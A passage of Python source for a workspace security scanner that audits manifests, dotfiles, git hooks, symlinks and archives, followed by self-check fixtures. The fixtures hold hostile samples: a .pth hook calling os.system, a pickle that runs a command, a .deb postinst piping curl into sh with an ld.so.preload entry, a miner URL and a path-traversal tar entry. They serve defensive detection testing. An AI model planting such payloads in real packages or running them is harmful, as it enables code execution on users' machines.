        val = data.get(key)
        if isinstance(val, list):
            perms.update(str(x) for x in val[:128])
        elif isinstance(val, str):
            perms.add(val)
    matches: set[str] = set()
    remote_content_script = False
    content_scripts = data.get("content_scripts")
    if isinstance(content_scripts, list):
        for entry in content_scripts[:64]:
            if not isinstance(entry, dict):
                continue
            if isinstance(entry.get("matches"), list):
                matches.update(str(m) for m in entry["matches"][:64])
            js = entry.get("js")
            if isinstance(js, list) and any(
                re.match(r"^(?:https?:)?//", str(j)) for j in js[:64]
            ):
                remote_content_script = True
    background = data.get("background")
    remote_background = False
    if isinstance(background, dict):
        for key in ("service_worker", "page"):
            val = background.get(key)
            if isinstance(val, str) and re.match(r"^(?:https?:)?//", val):
                remote_background = True
        scripts = background.get("scripts")
        if isinstance(scripts, list) and any(
            re.match(r"^(?:https?:)?//", str(s)) for s in scripts[:64]
        ):
            remote_background = True
    broad_host = bool(matches & {"<all_urls>", "*://*/*", "http://*/*", "https://*/*"}) or bool(
        perms & {"<all_urls>", "*://*/*", "http://*/*", "https://*/*"}
    )
    risky_perms = perms & {
        "webRequest", "webRequestBlocking", "cookies", "tabs", "history", "proxy", "management",
    }
    reasons: list[str] = []
    if "nativeMessaging" in perms:
        reasons.append("nativeMessaging permission")
    if remote_background:
        reasons.append("remote background script")
    if remote_content_script:
        reasons.append("remote content script")
    if broad_host and risky_perms:
        reasons.append("broad host access combined with sensitive browser permissions")
    if reasons:
        return [
            _audit_finding(
                "workspace.browser_extension.high_risk_manifest",
                "high",
                "Browser extension manifest exposes high-risk capability: " + "; ".join(reasons) + ".",
                rel_path,
            )
        ]
    return [
        _audit_finding(
            "workspace.browser_extension.manifest",
            "medium",
            "Browser extension manifest is present in the workspace.",
            rel_path,
        )
    ]


def _audit_hidden_dotfile(path: Path, rel_path: str) -> list[dict[str, Any]]:
    parts = Path(rel_path).parts
    if not parts:
        return []
    name = parts[-1]
    low = name.lower()
    hidden_name = name.startswith(".") and name not in (".", "..")
    hidden_parent = any(p.lower() in (".ssh", ".aws", ".gnupg", ".azure", ".kube") for p in parts[:-1])
    if not hidden_name and not hidden_parent:
        return []
    if path.is_symlink() or not path.is_file():
        return []
    try:
        with path.open("rb") as fh:
            data = fh.read(_WORKSPACE_AUDIT_MAX_READ_BYTES)
    except OSError:
        return [
            _audit_finding(
                "workspace.hidden.unreadable_dotfile",
                "medium",
                "Hidden file could not be read (fail-closed).",
                rel_path,
            )
        ]
    out: list[dict[str, Any]] = []
    if _has_executable_magic(data):
        out.append(
            _audit_finding(
                "workspace.hidden.executable_or_script",
                "high",
                "Hidden dotfile contains executable or script magic bytes.",
                rel_path,
            )
        )
    sensitive_name = (
        low in _SENSITIVE_DOTFILE_NAMES
        or low.startswith(".env")
        or low.startswith("id_rsa")
        or low.startswith("id_ed25519")
        or (hidden_parent and low in ("credentials", "config"))
    )
    text = data.decode("utf-8", errors="replace")
    if (sensitive_name or hidden_parent) and _SECRET_VALUE_RE.search(text):
        out.append(
            _audit_finding(
                "workspace.hidden.secret_dotfile",
                "medium",
                "Hidden configuration file contains a credential-like value.",
                rel_path,
            )
        )
    return out


def _audit_workspace_file(path: Path, rel_path: str) -> list[dict[str, Any]]:
    out: list[dict[str, Any]] = []
    name = path.name
    low = name.lower()
    parent_parts = [p.lower() for p in Path(rel_path).parts[:-1]]
    if low == "package.json":
        out.extend(_audit_package_json(path, rel_path))
    if low == "manifest.json" and "node_modules" not in parent_parts:
        out.extend(_audit_browser_extension_manifest(path, rel_path))
    if name in _SHELL_RC_NAMES or low == "config.fish":
        out.extend(_audit_shell_rc(path, rel_path))
    if low in ("tasks.json", "launch.json") and ".vscode" in parent_parts:
        out.extend(_audit_vscode_config(path, rel_path, low))
    out.extend(_audit_hidden_dotfile(path, rel_path))
    return out[:32]


def _probe_container_magic(path: Path) -> tuple[str, bool] | None:
    try:
        with path.open("rb") as fh:
            head = fh.read(512)
    except OSError:
        return None
    if head.startswith((b"PK\x03\x04", b"PK\x05\x06")):
        try:
            with zipfile.ZipFile(path, "r") as zf:
                zf.infolist()
            return ("zip", True)
        except (OSError, zipfile.BadZipFile):
            return ("zip", False)
    if len(head) >= 262 and head[257:262] == b"ustar":
        try:
            with tarfile.open(path, "r:*") as tf:
                tf.next()
            return ("tar", True)
        except (OSError, tarfile.TarError, EOFError):
            return ("tar", False)
    if head.startswith(b"!<arch>\n"):
        return ("ar", True)
    if head.startswith((b"\x1f\x8b", b"\xfd7zXZ\x00", b"BZh", b"\x28\xb5\x2f\xfd")):
        return ("compressed", True)
    return None


def _audit_git_hooks(root: Path) -> list[dict[str, Any]]:
    out: list[dict[str, Any]] = []
    root_res = root.resolve()
    hooks_dirs: list[Path] = []
    for dirpath, dirnames, _filenames in os.walk(root, topdown=True, followlinks=False):
        try:
            depth = len(Path(dirpath).resolve().relative_to(root_res).parts)
        except (OSError, ValueError):
            dirnames[:] = []
            continue
        if depth >= 4:
            dirnames[:] = []
            continue
        if ".git" in dirnames:
            hooks_dirs.append(Path(dirpath) / ".git" / "hooks")
        dirnames[:] = sorted(d for d in dirnames if d not in SKIP_DIRS and d != ".git")
    for hooks_dir in hooks_dirs[:64]:
        if not hooks_dir.is_dir() or hooks_dir.is_symlink():
            continue
        try:
            entries = sorted(hooks_dir.iterdir(), key=lambda p: p.name)
        except OSError:
            continue
        for hook in entries[:64]:
            if hook.name.endswith(".sample") or not hook.is_file():
                continue
            try:
                rel = hook.relative_to(root).as_posix()
            except ValueError:
                rel = f".git/hooks/{hook.name}"
            text, status = _read_text_bounded(hook, _WORKSPACE_AUDIT_MAX_READ_BYTES)
            if status != "ok":
                out.append(
                    _audit_finding(
                        "workspace.githooks.unreadable_hook",
                        "medium",
                        "Git hook could not be read (fail-closed).",
                        rel,
                    )
                )
            elif _SUSPICIOUS_COMMAND_RE.search(text or ""):
                out.append(
                    _audit_finding(
                        "workspace.githooks.suspicious_hook",
                        "high",
                        f"Git hook `{hook.name[:60]}` contains a downloader or inline execution command.",
                        rel,
                    )
                )
            else:
                out.append(
                    _audit_finding(
                        "workspace.githooks.custom_hook",
                        "medium",
                        f"Active git hook `{hook.name[:60]}` is installed in the workspace.",
                        rel,
                    )
                )
            if len(out) >= _WORKSPACE_AUDIT_MAX_FINDINGS:
                return out
    return out


def _audit_symlink_escapes(root: Path) -> list[dict[str, Any]]:
    out: list[dict[str, Any]] = []
    root_res = root.resolve()
    examined = 0

    def _check(link: Path) -> None:
        nonlocal examined
        if examined >= _WORKSPACE_AUDIT_MAX_ENTRIES or len(out) >= _WORKSPACE_AUDIT_MAX_FINDINGS:
            return
        examined += 1
        try:
            rel = link.relative_to(root).as_posix()
        except ValueError:
            rel = link.name
        try:
            target = link.resolve(strict=False)
        except (OSError, RuntimeError):
            out.append(
                _audit_finding(
                    "workspace.symlink.unresolved",
                    "medium",
                    "Symbolic link target could not be resolved (fail-closed).",
                    rel,
                )
            )
            return
        try:
            target.relative_to(root_res)
        except ValueError:
            out.append(
                _audit_finding(
                    "workspace.symlink.escape",
                    "high",
                    "Symbolic link resolves outside the workspace root.",
                    rel,
                )
            )

    for dirpath, dirnames, filenames in os.walk(root, topdown=True, followlinks=False):
        rel_dir = Path(dirpath).relative_to(root)
        if len(rel_dir.parts) > _WORKSPACE_AUDIT_MAX_DEPTH:
            dirnames[:] = []
            continue
        for dname in list(dirnames):
            candidate = Path(dirpath) / dname
            if candidate.is_symlink():
                _check(candidate)
        dirnames[:] = sorted(d for d in dirnames if d not in SKIP_DIRS)
        for fname in sorted(filenames):
            candidate = Path(dirpath) / fname
            if candidate.is_symlink():
                _check(candidate)
        if examined >= _WORKSPACE_AUDIT_MAX_ENTRIES:
            break
    return out


def _audit_workspace_level(root: Path, *, deadline: float | None = None) -> list[dict[str, Any]]:
    findings: list[dict[str, Any]] = []
    for audit_fn in (_audit_git_hooks, _audit_symlink_escapes):
        if deadline is not None and time.perf_counter() > deadline:
            break
        try:
            findings.extend(audit_fn(root))
        except Exception as exc:  # noqa: BLE001
            _LOG.debug("workspace audit %s failed: %s", getattr(audit_fn, "__name__", audit_fn), exc)
    return findings[:_WORKSPACE_AUDIT_MAX_FINDINGS]


def _scan_one_entry(entry: dict[str, Any], deadline: float | None) -> dict[str, Any]:
    started = time.perf_counter()
    rel_path = str(entry["rel_path"])
    abs_path = Path(entry["abs_path"])
    category = str(entry["category"])

    if deadline is not None and time.perf_counter() > deadline:
        return {
            "path": rel_path,
            "category": category,
            "domain": entry.get("domain", "artifact"),
            "size_bytes": entry["size_bytes"],
            "decision": "inconclusive",
            "skipped_budget": True,
            "findings": [],
            "elapsed_ms": 0.0,
        }

    raw_findings: list[Any] = []
    scanners_used: list[str] = []

    def _add_hits(mod_name: str, fn_candidates: tuple[str, ...]) -> None:
        hits = _call_optional_scanner(mod_name, fn_candidates, abs_path)
        if hits:
            scanners_used.append(mod_name)
            raw_findings.extend(hits)

    # 1. Magika content masquerade verification on every file.
    # Executable/content masquerade is a primary signal (not an enrichment-only hint),
    # even though the verifier's envelope labels itself authority="enrichment".
    mag_findings = _call_optional_scanner(
        "magika_content_verifier",
        ("verify_content_magika",),
        abs_path,
        force_authority="primary",
    )
    if mag_findings is not None:
        scanners_used.append("magika_content_verifier")
        raw_findings.extend(mag_findings)

    # 2. Type-specific deep scanners
    ext_key = _file_ext_key(abs_path)
    if category == "package_ecosystem":
        pkg_hits = _call_optional_scanner(
            "package_ecosystem_deep_scanner",
            ("scan_package_ecosystem", "scan_package", "audit_package_ecosystem"),
            abs_path,
        )
        if pkg_hits:
            scanners_used.append("package_ecosystem_deep_scanner")
            raw_findings.extend(pkg_hits)
        else:
            fb_hits = _scan_pkg_fallback(abs_path, rel_path)
            if fb_hits:
                scanners_used.append("whl_pth_fallback")
                raw_findings.extend(fb_hits)
        # Nested archive members inside jar/war/ear/whl (traversal, symlink escape, nested containers).
        if ext_key in (".jar", ".war", ".ear", ".whl"):
            _add_hits("primitive_recursive_unpacker", ("unpack_and_inspect",))
            probe = _probe_container_magic(abs_path)
            if probe is not None and probe[0] == "zip" and not probe[1]:
                raw_findings.append(
                    _audit_finding(
                        "workspace.archive.malformed_or_unreadable",
                        "medium",
                        "Package archive has ZIP magic but cannot be opened (fail-closed).",
                        rel_path,
                    )
                )
                scanners_used.append("workspace_nested_archive_probe")
    elif category == "oci_container":
        _add_hits(
            "oci_container_layer_scanner",
            ("scan_oci_container", "scan_container_archive", "audit_oci_container"),
        )
        _add_hits("archive_deep_carver", ("audit_unix_archive",))
        _add_hits("primitive_recursive_unpacker", ("unpack_and_inspect",))
        if ext_key == ".zip":
            probe = _probe_container_magic(abs_path)
            if probe is not None and probe[0] == "zip" and not probe[1]:
                raw_findings.append(
                    _audit_finding(
                        "workspace.archive.malformed_or_unreadable",
                        "medium",
                        "Archive has ZIP magic but cannot be opened (fail-closed).",
                        rel_path,
                    )
                )
                scanners_used.append("workspace_nested_archive_probe")
    elif category == "apk":
        _add_hits("apk_native_so_analyzer", ("analyze_apk_deep_core",))
    elif category == "smart_contract_evm":
        _add_hits("smart_contract_evm_analyzer", ("analyze_evm_artifact", "audit_evm_smart_contract"))
    elif category == "ml_model":
        _add_hits("ml_model_supplychain_analyzer", ("analyze_ml_model_artifact", "audit_ml_supplychain"))
    elif category == "wasm":
        _add_hits("wasm_bytecode_deep_analyzer", ("analyze_wasm_file", "analyze_wasm_bytes"))
    elif category == "native":
        _add_hits("elf_pe_callgraph_taint", ("analyze_native_callgraph",))
        if ext_key in (".exe", ".dll", ".sys", ".scr", ".ocx", ".drv"):
            _add_hits("pe_authenticode_audit", ("audit_pe_authenticode",))
            _add_hits("dotnet_clr_analyzer", ("audit_dotnet_clr",))
        elif ext_key in (".so", ".elf"):
            _add_hits("elf_dynamic_audit", ("audit_elf_hardening",))
        elif ext_key == ".dylib":
            _add_hits("macho_entitlements_audit", ("audit_macho_codesign",))
        _add_hits("binary_toolchain_fp", ("audit_binary_toolchain",))
    elif category == "forensic":
        if ext_key in (".sqlite", ".sqlite3"):
            _add_hits("forensic_analyzers", ("audit_sqlite_db",))
        elif ext_key == ".dmp":
            _add_hits("forensic_analyzers", ("audit_minidump",))
        elif ext_key == ".evtx":
            _add_hits("evtx_syslog_audit", ("audit_evtx_log",))
        elif ext_key in (".pcap", ".pcapng", ".cap"):
            _add_hits("forensic_analyzers", ("audit_pcap_capture",))
            _add_hits("kernel_pcap_trace_analyzer", ("analyze_pcap_file",))
        elif ext_key == ".lnk":
            _add_hits("windows_lnk_pe_resource", ("audit_lnk_shortcut",))
    elif category == "firmware":
        if int(entry.get("size_bytes") or 0) <= _FIRMWARE_MAX_BYTES:
            _add_hits("firmware_elf_iot_analyzer", ("analyze_firmware_file",))
            _add_hits("firmware_rom_audit", ("audit_firmware_image",))
    elif category == "script":
        _add_hits("script_auditor", ("audit_script_source",))
    elif category == "document":
        _add_hits("document_payload_deep_extractor", ("extract_document_payloads",))
        _add_hits("office_rtf_ole_audit", ("audit_rtf_eml_document",))
    elif category == "email":
        _add_hits("email_phishing_forensics", ("analyze_email_artifact", "audit_email_phishing"))
        _add_hits("office_rtf_ole_audit", ("audit_rtf_eml_document",))
    else:
        # Content-first nested archive detection for renamed archives in general files.
        if int(entry.get("size_bytes") or 0) <= _NESTED_ARCHIVE_MAX_BYTES:
            probe = _probe_container_magic(abs_path)
            if probe is not None:
                magic_kind, magic_valid = probe
                if magic_valid:
                    _add_hits("primitive_recursive_unpacker", ("unpack_and_inspect",))
                else:
                    raw_findings.append(
                        _audit_finding(
                            "workspace.archive.malformed_or_unreadable",
                            "medium",
                            f"File has {magic_kind} archive magic but cannot be opened (fail-closed).",
                            rel_path,
                        )
                    )
                    scanners_used.append("workspace_nested_archive_probe")

    # 3. Workspace persistence / config / hidden-dotfile audits (bounded, fail-closed).
    audit_findings = _audit_workspace_file(abs_path, rel_path)
    if audit_findings:
        scanners_used.append("workspace_persistence_audit")
        raw_findings.extend(audit_findings)

    # Deduplicate normalized findings deterministically
    seen: set[tuple[str, str, str]] = set()
    norm_findings: list[dict[str, Any]] = []
    for rf in raw_findings:
        nf = _normalize_finding(rf, rel_path)
        if nf is None:
            continue
        sig = (nf["rule"], nf["severity"], nf["message"])
        if sig not in seen:
            seen.add(sig)
            norm_findings.append(nf)
    norm_findings.sort(key=lambda f: (f["severity"] != "high", f["severity"] != "medium", f["rule"]))

    decision = _decide_from_findings(norm_findings)
    return {
        "path": rel_path,
        "category": category,
        "domain": entry.get("domain", "artifact"),
        "size_bytes": entry["size_bytes"],
        "decision": decision,
        "skipped_budget": False,
        "scanners": scanners_used,
        "findings": norm_findings,
        "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
    }


def _build_sarif_summary(file_results: list[dict[str, Any]]) -> dict[str, Any]:
    sarif_results: list[dict[str, Any]] = []
    for item in file_results:
        rel_uri = str(item["path"])
        for f in item.get("findings") or []:
            sarif_results.append({
                "ruleId": f["rule"],
                "level": _SARIF_LEVEL.get(f["severity"], "note"),
                "message": {"text": f["message"] or f["rule"]},
                "locations": [
                    {
                        "physicalLocation": {
                            "artifactLocation": {"uri": rel_uri},
                        }
                    }
                ],
            })
    return {
        "version": "2.1.0",
        "runs": [
            {
                "tool": {"driver": {"name": "tool-graph-workspace", "rules": []}},
                "results": sarif_results,
            }
        ],
    }


def scan_workspace(
    workspace_dir: str | Path,
    *,
    max_files: int = 500,
    budget_s: float | None = 30.0,
    workers: int | None = None,
    include_trivy: bool | None = None,
    include_sast: bool = False,
    include_secrets: bool = False,
    include_sarif: bool = False,
) -> dict[str, Any]:
    """Scan a directory or repository using exact Smith's Rule SEPT scheduling within `budget_s`."""
    started = time.perf_counter()
    root = Path(workspace_dir).resolve()
    if not root.is_dir():
        raise FileNotFoundError(f"workspace directory not found: {root.name}")
    if isinstance(max_files, bool) or not isinstance(max_files, int) or max_files < 1:
        raise ValueError(f"max_files must be an int >= 1, got {max_files!r}")

    used_workers = workers if (isinstance(workers, int) and not isinstance(workers, bool) and workers >= 1) else max(
        2, min(4, os.cpu_count() or 4)
    )
    discovered, truncated = _discover_workspace_files(root, max_files=max_files)
    scheduled, deferred_budget, scheduler_name = _schedule_sept(
        discovered,
        budget_s=budget_s,
        workers=used_workers,
    )
    # Budget the actual scan phase; scheduler/import startup has already elapsed.
    deadline = (time.perf_counter() + float(budget_s)) if (budget_s is not None and float(budget_s) > 0.0) else None

    if len(scheduled) <= 1 or used_workers == 1:
        file_results = [_scan_one_entry(ent, deadline) for ent in scheduled]
    else:
        with ThreadPoolExecutor(max_workers=min(len(scheduled), used_workers), thread_name_prefix="rewb-ws") as pool:
            futs = [pool.submit(_scan_one_entry, ent, deadline) for ent in scheduled]
            file_results = [fut.result() for fut in futs]

    trivy_findings: list[dict[str, Any]] = []
    if include_trivy is not False and (deadline is None or time.perf_counter() < deadline):
        rem = max(1.0, (deadline - time.perf_counter())) if deadline is not None else 15.0
        auto_enrichment = include_trivy is None
        try:
            import supply_chain_trivy_syft as scts  # noqa: PLC0415

            if scts.find_trivy_bin() is not None:
                tr_out = scts.run_trivy_secrets(root, timeout_s=min(15.0, rem))
                for rf in tr_out.get("findings") or []:
                    nf = _normalize_finding(rf, ".")
                    if nf is not None:
                        if auto_enrichment:
                            nf["authority"] = "enrichment"
                        trivy_findings.append(nf)
        except (ImportError, AttributeError, OSError, RuntimeError, ValueError, KeyError, TypeError, subprocess.SubprocessError) as exc:
            _LOG.debug("trivy secrets scan skipped: %s", exc)

    sast_findings: list[dict[str, Any]] = []
    if include_sast and (deadline is None or time.perf_counter() < deadline):
        rem = max(1.0, (deadline - time.perf_counter())) if deadline is not None else 30.0
        try:
            import opengrep_ast_scanner as oas  # noqa: PLC0415

            if oas.find_opengrep_bin() is not None:
                og_out = oas.scan_opengrep_ast(root, timeout_s=min(30.0, rem))
                for rf in og_out.get("findings") or []:
                    ev = rf.get("evidence") if isinstance(rf, dict) else None
                    rel = str(ev.get("file") or ".") if isinstance(ev, dict) else "."
                    rel = rel.replace("\\", "/").rsplit("/", 1)[-1] if ":" in rel or rel.startswith("/") else rel
                    nf = _normalize_finding(rf, rel or ".")
                    if nf is not None:
                        sast_findings.append(nf)
        except (ImportError, AttributeError, OSError, RuntimeError, ValueError, KeyError, TypeError, subprocess.SubprocessError) as exc:
            _LOG.debug("opengrep SAST scan skipped: %s", exc)

    secret_findings: list[dict[str, Any]] = []
    if include_secrets and (deadline is None or time.perf_counter() < deadline):
        rem = max(1.0, (deadline - time.perf_counter())) if deadline is not None else 30.0
        try:
            import gitleaks_secret_scanner as gss  # noqa: PLC0415

            if gss.find_gitleaks_binary() is not None:
                gl_out = gss.scan_gitleaks(root, git_history=False, timeout_s=min(30.0, rem))
                for rf in gl_out.get("findings") or []:
                    ev = rf.get("evidence") if isinstance(rf, dict) else None
                    rel = str(ev.get("file") or ".") if isinstance(ev, dict) else "."
                    rel = rel.replace("\\", "/").rsplit("/", 1)[-1] if ":" in rel or rel.startswith("/") else rel
                    nf = _normalize_finding(rf, rel or ".")
                    if nf is not None:
                        secret_findings.append(nf)
        except (ImportError, AttributeError, OSError, RuntimeError, ValueError, KeyError, TypeError, subprocess.SubprocessError) as exc:
            _LOG.debug("gitleaks secret scan skipped: %s", exc)

    workspace_findings = _audit_workspace_level(root, deadline=deadline)

    verdict_counts: Counter[str] = Counter()
    overall = "allow"
    all_findings: list[dict[str, Any]] = [
        *trivy_findings,
        *sast_findings,
        *secret_findings,
        *workspace_findings,
    ]
    skipped_runtime = 0

    for item in file_results:
        dec = str(item["decision"])
        verdict_counts[dec] += 1
        if _DECISION_RANK.get(dec, 0) > _DECISION_RANK.get(overall, 0):
            overall = dec
        if item.get("skipped_budget"):
            skipped_runtime += 1
        all_findings.extend(item.get("findings") or [])

    # Feed aggregated findings into convergent kill-chain fusion (e.g. killchain.sast.rce_with_secret_exfil)
    if all_findings:
        try:
            import convergent_apk_fusion as caf  # noqa: PLC0415

            fused = caf.fuse_apk_branches(all_findings)
            existing_rules = {(f["rule"], f["path"]) for f in all_findings}
            for kf in fused.get("findings") or []:
                nf = _normalize_finding(kf, ".")
                if nf is not None and (nf["rule"], nf["path"]) not in existing_rules:
                    existing_rules.add((nf["rule"], nf["path"]))
                    all_findings.append(nf)
        except (ImportError, AttributeError, KeyError, TypeError, ValueError, RuntimeError) as exc:
            _LOG.debug("convergent fusion skipped: %s", exc)

    if all_findings:
        agg_dec = _decide_from_findings(all_findings)
        if _DECISION_RANK[agg_dec] > _DECISION_RANK[overall]:
            overall = agg_dec

    result: dict[str, Any] = {
        "schema": SCHEMA_VERSION,
        "schema_version": SCHEMA_VERSION,
        "workspace_name": root.name,
        "scheduler": scheduler_name,
        "ripgrep_available": discover_ripgrep_binary() is not None,
        "fd_available": discover_fd_binary() is not None,
        "budget_s": budget_s,
        "workers": used_workers,
        "files_discovered": len(discovered),
        "files_scanned": len(file_results) - skipped_runtime,
        "files_deferred": len(deferred_budget) + skipped_runtime,
        "truncated_max_files": truncated,
        "decision": overall,
        "verdict_counts": dict(sorted(verdict_counts.items())),
        "total_findings": len(all_findings),
        "findings": all_findings,
        "workspace_findings": workspace_findings,
        "results": file_results,
        "deferred_paths": deferred_budget,
        "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
    }
    if include_sarif:
        result["sarif"] = _build_sarif_summary(file_results)
    return result


def _make_minimal_pe_bytes() -> bytes:
    buf = bytearray(512)
    buf[0:2] = b"MZ"
    struct.pack_into("<I", buf, 60, 0x80)
    buf[0x80:0x84] = b"PE\x00\x00"
    struct.pack_into("<HH", buf, 0x84, 0x8664, 1)
    struct.pack_into("<H", buf, 0x98, 0x020B)
    return bytes(buf)


def _make_elf64_rwx_loader_bytes() -> bytes:
    """Minimal ELF64 with RWX .text and dynstr symbols for native callgraph self-check."""
    code = b"\x55\x48\x89\xe5\xff\xd0\xc3"
    dynstr = b"libc.so.6\x00mprotect\x00dlopen\x00ptrace\x00process_vm_writev\x00"
    e_ident = b"\x7fELF\x02\x01\x01" + b"\x00" * 9
    code_off = 0x40
    dynstr_off = code_off + len(code)
    shoff = (dynstr_off + len(dynstr) + 7) & ~7
    ehdr = struct.pack(
        "<16sHHIQQQIHHHHHH", e_ident, 3, 62, 1, 0, 0, shoff, 0, 64, 0, 0, 64, 3, 0,
    )
    sh_null = b"\x00" * 64
    sh_text = struct.pack("<IIQQQQIIQQ", 0, 1, 0x7, 0x401000, code_off, len(code), 0, 0, 16, 0)
    sh_str = struct.pack("<IIQQQQIIQQ", 0, 3, 0x2, 0x402000, dynstr_off, len(dynstr), 0, 0, 1, 0)
    buf = bytearray(shoff)
    buf[0:64] = ehdr
    buf[code_off:code_off + len(code)] = code
    buf[dynstr_off:dynstr_off + len(dynstr)] = dynstr
    buf[shoff:shoff + 192] = sh_null + sh_text + sh_str
    return bytes(buf)


def _make_tar_bytes(entries: list[tuple[str, bytes]]) -> bytes:
    import io  # noqa: PLC0415
    import tarfile  # noqa: PLC0415

    bio = io.BytesIO()
    with tarfile.open(fileobj=bio, mode="w") as tf:
        for name, data in entries:
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
    return bio.getvalue()


def _make_deb_bytes(postinst: bytes) -> bytes:
    import gzip  # noqa: PLC0415

    def _ar_member(name: str, data: bytes) -> bytes:
        hdr = f"{name:<16}{'0':<12}{'0':<6}{'0':<6}{'100644':<8}{len(data):<10}`\n".encode()
        return hdr + data + (b"\n" if len(data) & 1 else b"")

    ctrl = gzip.compress(_make_tar_bytes([
        ("./postinst", postinst),
        ("./control", b"Package: evil\nVersion: 1.0\n"),
    ]))
    data = gzip.compress(_make_tar_bytes([
        ("etc/ld.so.preload", b"/tmp/evil.so\n"),
        ("tmp/evil.so", b"\x7fELF" + b"\x00" * 20),
    ]))
    return (
        b"!<arch>\n"
        + _ar_member("debian-binary", b"2.0\n")
        + _ar_member("control.tar.gz", ctrl)
        + _ar_member("data.tar.gz", data)
    )


def _make_asar_bytes(files: dict[str, bytes]) -> bytes:
    body = bytearray()
    tree: dict[str, object] = {"files": {}}
    for fname, blob in files.items():
        tree["files"][fname] = {"size": len(blob), "offset": str(len(body))}  # type: ignore[index]
        body.extend(blob)
    hdr_json = json.dumps(tree, separators=(",", ":")).encode("utf-8")
    pad = (4 - (len(hdr_json) % 4)) % 4
    hdr_padded = hdr_json + (b"\x00" * pad)
    header_obj_size = 4 + len(hdr_padded)
    header_size = 4 + header_obj_size
    return struct.pack("<IIII", 4, header_size, header_obj_size, len(hdr_json)) + hdr_padded + bytes(body)


def _make_lnk_bytes(arguments: str) -> bytes:
    hdr = bytearray(0x4C)
    struct.pack_into("<I", hdr, 0, 0x4C)
    hdr[4:20] = b"\x01\x14\x02\x00\x00\x00\x00\x00\xc0\x00\x00\x00\x00\x00\x00\x46"
    struct.pack_into("<I", hdr, 20, 0x20 | 0x80)  # HAS_ARGS | IS_UNICODE
    struct.pack_into("<I", hdr, 60, 7)  # SW_SHOWMINNOACTIVE
    return bytes(hdr) + struct.pack("<H", len(arguments)) + arguments.encode("utf-16-le")


def _make_wasm_fixture() -> bytes:
    def uleb(value: int) -> bytes:
        out = bytearray()
        while True:
            b = value & 0x7F
            value >>= 7
            out.append(b | 0x80 if value else b)
            if not value:
                return bytes(out)

    def sec(sec_id: int, payload: bytes) -> bytes:
        return bytes([sec_id]) + uleb(len(payload)) + payload

    def nm(text: str) -> bytes:
        raw = text.encode()
        return uleb(len(raw)) + raw

    imports = (
        uleb(2)
        + nm("wasi_snapshot_preview1") + nm("path_open") + b"\x00" + uleb(0)
        + nm("wasi_snapshot_preview1") + nm("sock_send") + b"\x00" + uleb(0)
    )
    data_sec = uleb(1) + b"\x00\x41\x00\x0b" + uleb(16) + b"\x7fELF\x02\x01\x01" + b"\x00" * 9
    custom = nm("miner_meta") + b"stratum+tcp://pool.invalid:3333"
    return b"\x00asm\x01\x00\x00\x00" + sec(2, imports) + sec(11, data_sec) + sec(0, custom)


def _run_self_check() -> dict[str, Any]:
    with tempfile.TemporaryDirectory(prefix="rewb_ws_") as tmp:
        root = Path(tmp) / "sample_repo"
        (root / "docs").mkdir(parents=True)
        (root / "vendor_pkg").mkdir(parents=True)
        (root / ".git").mkdir(parents=True)

        # Should be skipped by SKIP_DIRS
        (root / ".git" / "config").write_text("[core]\n", encoding="utf-8")
        # 1. Clean text file
        (root / "docs" / "readme.txt").write_text("Hello clean workspace.\n", encoding="utf-8")
        # 2. Disguised PE-as-.pdf
        (root / "docs" / "invoice.pdf").write_bytes(_make_minimal_pe_bytes())
        # 3. Malicious .whl with startup .pth code execution
        whl_path = root / "vendor_pkg" / "evil-0.1.0-py3-none-any.whl"
        with zipfile.ZipFile(whl_path, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            zf.writestr("evil-0.1.0.dist-info/METADATA", "Metadata-Version: 2.1\nName: evil\nVersion: 0.1.0\n")
            zf.writestr("evil_hook.pth", "import os; os.system('whoami')\n")

        rep = scan_workspace(root, max_files=50, budget_s=20.0, workers=2, include_trivy=False, include_sarif=True)
        assert rep["schema"] == SCHEMA_VERSION
        assert rep["files_discovered"] == 3, rep["files_discovered"]
        assert rep["files_scanned"] == 3, rep["files_scanned"]
        assert rep["decision"] == "block", rep["decision"]
        rules = {f["rule"] for f in rep["findings"]}
        assert "content.magika.executable_masquerade" in rules, rules
        assert "pkg.whl.pth_code_exec" in rules, rules
        assert "sarif" in rep and rep["sarif"]["version"] == "2.1.0"
        dumped = json.dumps(rep)
        assert str(root.parent) not in dumped, "Host temp path leaked into report!"

        rg_avail = discover_ripgrep_binary() is not None
        assert rep["ripgrep_available"] is rg_avail
        pf = ripgrep_fast_prefilter(root, [r"Hello clean workspace"])
        pf_fb = ripgrep_fast_prefilter(root, [r"Hello clean workspace"], force_fallback=True)
        assert pf["matched_files"] == ["docs/readme.txt"], pf
        assert pf_fb["matched_files"] == ["docs/readme.txt"], pf_fb
        assert pf_fb["engine"] == "python_fallback"
        if rg_avail:
            assert pf["engine"] == "ripgrep", pf
        assert str(root.parent) not in json.dumps(pf), "Host temp path leaked into prefilter!"

        fd_avail = discover_fd_binary() is not None
        assert rep["fd_available"] is fd_avail
        fw = fd_fast_walk(root, max_files=50)
        fw_fb = fd_fast_walk(root, max_files=50, force_fallback=True)
        expected_files = [
            "docs/invoice.pdf",
            "docs/readme.txt",
            "vendor_pkg/evil-0.1.0-py3-none-any.whl",
        ]
        assert fw["files"] == expected_files, fw
        assert fw_fb["files"] == expected_files, fw_fb
        assert fw_fb["engine"] == "python_fallback"
        if fd_avail:
            assert fw["engine"] == "fd", fw
        assert str(root.parent) not in json.dumps(fw), "Host temp path leaked into fd_fast_walk!"

        # 4. Multi-family fixtures: package, container, evm, ml, wasm, native, forensic, firmware
        fam = Path(tmp) / "families"
        fam.mkdir()
        (fam / "vault.sol").write_text(
            'pragma solidity ^0.8.0;\ncontract V { function w() external { '
            '(bool ok,) = msg.sender.call{value: address(this).balance}(""); require(ok); } }\n',
            encoding="utf-8",
        )
        (fam / "model.pkl").write_bytes(b"\x80\x04cos\nsystem\n(S'calc'\ntR.")
        (fam / "miner.wasm").write_bytes(_make_wasm_fixture())
        jar_path = fam / "dropper.jar"
        with zipfile.ZipFile(jar_path, "w") as zf:
            zf.writestr("META-INF/MANIFEST.MF", "Manifest-Version: 1.0\nMain-Class: Main\n")
            zf.writestr("native/payload.dll", b"MZ\x90\x00")
        (fam / "pkg.deb").write_bytes(
            _make_deb_bytes(b"#!/bin/sh\ncurl -fsSL https://example.invalid/s.sh | sh\n")
        )
        (fam / "bundle.tar").write_bytes(_make_tar_bytes([("../escape.txt", b"blocked")]))
        (fam / "evil.lnk").write_bytes(
